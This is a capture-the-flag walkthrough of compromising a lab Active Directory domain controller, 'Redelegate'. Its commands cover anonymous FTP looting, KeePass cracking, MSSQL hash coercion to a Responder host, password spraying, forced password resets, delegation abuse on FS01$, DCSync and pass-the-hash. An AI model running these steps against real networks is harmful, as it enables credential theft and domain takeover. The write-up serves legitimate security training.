---
publish: true
title: Redelegate
created: 2026-12-28T23:02:25.211Z
modified: 2026-12-31T05:15:50.292Z
---

![](<attachments/Pasted image 20261231001537.png>)

Initial Nmap Scan:
```
sudo nmap -sC -sV -Pn -oA nmap_scan 10.129.234.50
```

Nmap result:
```
PORT     STATE SERVICE       VERSION  
21/tcp   open  ftp           Microsoft ftpd  
| ftp-anon: Anonymous FTP login allowed (FTP code 230)  
| 10-20-24  12:11AM                  434 CyberAudit.txt  
| 10-20-24  04:14AM                 2622 Shared.kdbx  
|_10-20-24  12:26AM                  580 TrainingAgenda.txt  
| ftp-syst:    
|_  SYST: Windows_NT  
53/tcp   open  domain        Simple DNS Plus  
80/tcp   open  http          Microsoft IIS httpd 10.0  
| http-methods:    
|_  Potentially risky methods: TRACE  
|_http-server-header: Microsoft-IIS/10.0  
|_http-title: IIS Windows Server  
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-28 23:04:10Z)  
135/tcp  open  msrpc         Microsoft Windows RPC  
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn  
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: redelegate.vl, Site: Default-First-Site-Name)  
445/tcp  open  microsoft-ds?  
464/tcp  open  kpasswd5?  
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0  
636/tcp  open  tcpwrapped  
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: redelegate.vl, Site: Default-First-Site-Name)  
3269/tcp open  tcpwrapped  
3389/tcp open  ms-wbt-server Microsoft Terminal Services  
| rdp-ntlm-info:    
|   Target_Name: REDELEGATE  
|   NetBIOS_Domain_Name: REDELEGATE  
|   NetBIOS_Computer_Name: DC  
|   DNS_Domain_Name: redelegate.vl  
|   DNS_Computer_Name: dc.redelegate.vl  
|   DNS_Tree_Name: redelegate.vl  
|   Product_Version: 10.0.20348  
|_  System_Time: 2026-12-28T23:04:18+00:00  
|_ssl-date: 2026-12-28T23:04:26+00:00; -38s from scanner time.  
| ssl-cert: Subject: commonName=dc.redelegate.vl  
| Not valid before: 2026-12-27T23:02:17  
|_Not valid after:  2027-06-28T23:02:17  
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)  
|_http-title: Not Found  
|_http-server-header: Microsoft-HTTPAPI/2.0  
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

My immediate thought is to review what we discovered with the FTP anonymous access script in the output above:
![](<attachments/Pasted image 20261228181141.png>)

```
ftp -p 10.129.234.50 21
```

Using the name "Anonymous" when asked and no password when prompted.
```
binary
mget *
```

So looking at the output, it looks like we have some Cybersecurity guidelines in place
![](<attachments/Pasted image 20261228181426.png>)

Then, of course, the Shared.kdbx is a keepass database file. We can pull a hash to try cracking the database password:
```
keepass2john Shared.kdbx > keepassDBhash
```

Then attempt to brute force it with john 
```
john keepassDBhash --wordlist=rockyou.txt
```

While I wait on that, these are some nice clues from our output earlier.
![](<attachments/Pasted image 20261228183141.png>)

"SeasonYear!" could have been a password format someone had so i'll add it to my password list (e.g. Fall2024!). Weak passwords are listed as an issue in the environment, and in the remediation steps, it is not confirmed that the users have actually changed them. They have only been prompted to. I'll make a quick password list using psudohash.py to make variations of the mentioned password format:

```
./psudohash.py -w Spring,Summer,Fall,Autumn,Winter -y 2015-2027 -ap '!' -cpa -cpo -o passlist.txt
```

The brute forcing we have left in the background hasn't seemed to crack yet, so we'll try to crack the has with our new password list. 

```
john keepassDBhash --wordlist=passlist.txt
```

![](<attachments/Pasted image 20261229173607.png>)

We uncover the password successfully. 

```
keepassxc Shared.kdbx
```

Entering the password and seeing the info, I decide to export it all to a CSV to make it much easier.

![](<attachments/Pasted image 20261229175445.png>)

It appears we have came across valuable information, which I will add all these entries to my userlist/passlist, then of course, see if any of these credentials can get us somewhere.

```
impacket-mssqlclient "redelegate.vl"/"SQLGuest":"<Password>"@10.129.234.50
```

This gets us into the SQL instance, which our account is supposedly just guest access. The first thing I like to try is getting the hash of the SQL service account:

On our attacker machine:
```
sudo responder -I tun0
```

In the MSSQL CLI:
```
EXEC xp_dirtree '\\10.10.16.212\share';
```

![](<attachments/Pasted image 20261229181732.png>)

This appears to be successful. We attempted to crack this hash with john, however, it turned out to be a dead end. I decided to rid-brute the MSSQL service to expand on our userlist 
```
nxc mssql 10.129.234.50 -u 'REDELEGATE\SQLGuest' -p '<Password>' --local-auth --rid-brute
```

![](<attachments/Pasted image 20261229194034.png>)

A simple way for us to filter the output for a userlist is this piped command:

```
nxc mssql 10.129.234.50 -u 'REDELEGATE\SQLGuest' -p '<Password>' --local-auth --rid-brute | sed -n 's/.*REDELEGATE\\\(.*\)/\1/p' | grep -vE '\$| ' | sort -u > users
```

![](<attachments/Pasted image 20261229194105.png>)

Now since we read earlier that weak passwords were an issue, and really all we have been trying to finally get ahold of is usernames, I want to run a password spray with all the passwords we know and speculate.

```
nxc smb 10.129.234.50 -u users -p passslist.txt
```

We got a positive hit on a user
```
redelegate.vl\Marie.Curie:<Password>
```

With our AD initial access find, i'd like to first run bloodhound, grab some data, and quickly identify any excessive permissions from our user
```
netexec ldap 'redelegate.vl' -u 'Marie.Curie' -p '<Password>' --bloodhound --collection All --dns-server 10.129.234.50
```

After uploading the data from our collector to our bloodhound instance, it appears we got a fantastic find. Our user is apart of the HELPDESK group which can reset the password of various users:
![](<attachments/Pasted image 20261229195238.png>)

For the sake of efficiency, I want to abuse the user which will lead me further towards escalation. In this case, Helen.Frost seems to be the user with meaningful privileges, as she is apart of the "IT" group and has 'GenericAll' permissions over FS01.REDELEGAT.VL

![](<attachments/Pasted image 20261229195540.png>)

We will reset the password for Helen.Frost as so:
```
bloodyad --host 10.129.234.50 -d redelegate.vl -u 'Marie.Curie' -p '<Password>' set password Helen.Frost NewPassword123!
```

Then I just quickly confirmed that the change was successful
![](<attachments/Pasted image 20261229200032.png>)

Helen is apart of the Remote Management Users, so I should be able to hop in and see if we got our first flag:
```
evil-winrm -i 10.129.234.50 -u 'helen.frost' -p 'NewPassword123!'
```

![](<attachments/Pasted image 20261229200706.png>)

Next, we're going to want to take a closer look at the attack path we saw earlier. It is the reason I chose Helen.Frost's account. It looks like we are going to be able to perform a Resource-Based Constrained Delegation attack. 

to quickly find the IP of FS01, we query the server:
```
nslookup FS01.redelegate.vl 10.129.234.50
```

We see that it is sitting on 10.10.118.126, we will add this to our /etc/hosts file as well in case we need it. By now, we should have the following entries:
![](<attachments/Pasted image 20261230174430.png>)

I tried initially to create a computer account, that way we wouldn't have to disturb the FS01 computer, however, it looks like we are limited by some policies in play
```
bloodyad --host 10.129.234.50 -d redelegate.vl -u helen.frost -p 'NewPassword123!' add computer EVIL 'Evil123!'
```

![](<attachments/Pasted image 20261230182428.png>)

So we will go back to our Evil-Winrm session and abuse FS01 itself. We are going to want to tell the DC "FS01 is allowed to grab a Kerberos ticket _on behalf of any user_, even a user who never actually logged into FS01."
```
Set-ADAccountControl -Identity "FS01$" -TrustedToAuthForDelegation $True
```

After that, we can specify that the above account can impersonate anyone, specifically when interacting with LDAP. (This is intentional because it is what gets us DCsync).
```
Set-ADObject -Identity "CN=FS01,CN=COMPUTERS,DC=REDELEGATE,DC=VL" -Add @{"msDS-AllowedToDelegateTo"="ldap/dc.redelegate.vl"}
```

We also need to be able to control the FS01$ account to pull this impersonation off, so we set a password for it that we can use We're able to do this because of the GenericAll permissions our compromised user has.
```
Set-ADAccountPassword -Identity "FS01$" -Reset -NewPassword (ConvertTo-SecureString 'Password123!' -AsPlainText -Force)
```

Back to our attack machine, we want to impersonate the dc$ account using the FS01$ (Since it has the delegation to do so, which we setup in the first place):
```
impacket-getST 'redelegate.vl/FS01$:Password123!' -spn ldap/dc.redelegate.vl -impersonate 'dc$' -dc-ip 10.129.234.50
```

This gets us a TGT. We will set this for our KRB5CCNAME variable
```
export KRB5CCNAME=dc\$@ldap_dc.redelegate.vl@REDELEGATE.VL.ccache
```

Abuse DCsync
```
impacket-secretsdump -k -no-pass dc.redelegate.vl -use-vss
```

![](<attachments/Pasted image 20261230180533.png>)

Which allows us to successfully dump the hashes on the DC. 

```
evil-winrm -i 10.129.234.50 -u 'Administrator' -H '<hash>'
```

![](<attachments/Pasted image 20261230180649.png>)

This finally gets us to root. 